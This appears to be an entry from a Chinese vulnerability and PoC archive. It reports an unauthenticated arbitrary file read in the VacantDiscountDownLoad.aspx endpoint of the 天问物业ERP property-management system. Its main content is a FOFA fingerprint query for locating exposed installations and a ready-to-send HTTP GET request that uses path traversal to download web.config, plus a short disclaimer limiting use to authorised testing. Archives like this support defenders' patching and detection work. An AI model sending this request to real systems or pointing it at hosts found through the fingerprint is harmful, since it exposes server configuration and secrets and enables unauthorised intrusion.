---
title: 天问物业ERP系统VacantDiscountDownLoad存在任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: 天问
product: 天问物业ERP系统
published: '2024-07-27'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7670.html
biupoc_url: https://poc.biu.life/ti/UQ1PMLjct08JPHpNmQYcpliUIlwavEZkXfhAnxVo7NRFcwUX6LXQA_32Js_Y8ieRmw3sywieNnwAN1Xz5RkqhVCYo_fL-xm6A-A1XfM4WWh5_Ot3BPbowz1v3Swy6ChIFAVxRQ
references:
- https://www.ddpoc.com/DVB-2024-7670.html
---

# 天问物业ERP系统VacantDiscountDownLoad存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UQ1PMLjct08JPHpNmQYcpliUIlwavEZkXfhAnxVo7NRFcwUX6LXQA_32Js_Y8ieRmw3sywieNnwAN1Xz5RkqhVCYo_fL-xm6A-A1XfM4WWh5_Ot3BPbowz1v3Swy6ChIFAVxRQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：天问物业ERP系统
- **收录日期**：2024-07-27
- **PoC 状态**：Public

## 描述

天问物业ERP是一款专为物业管理行业设计的企业资源计划软件。天问物业ERP系统 VacantDiscountDownLoad接口处存在任意文件读取漏洞，未经身份验证的攻击者可以利用此漏洞读取系统内部配置文件，造成信息泄露，导致系统处于极不安全的状态。

## PoC

```http
# 天问物业ERP系统VacantDiscountDownLoad存在任意文件读取漏洞



天问物业ERP系统` /HM/M_main/InformationManage/VacantDiscountDownLoad.aspx `接口处存在任意文件读取漏洞，未经身份验证的攻击者可以利用此漏洞读取系统内部配置文件，造成信息泄露，导致系统处于极不安全的状态。



## fofa



```yaml

body="天问物业ERP系统" || body="国家版权局软著登字第1205328号" || body="/HM/M_Main/frame/sso.aspx"

```



## poc



```java

GET /HM/M_main/InformationManage/VacantDiscountDownLoad.aspx?VacantDiscountFile=../web.config HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.77 Safari/537.36

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.9

Connection: close

```
```

独立文件：[`pocs/2024/2024_天问物业erp系统vacantdiscountdownload存在任意文件读取漏洞.http`](../../pocs/2024/2024_天问物业erp系统vacantdiscountdownload存在任意文件读取漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7670.html
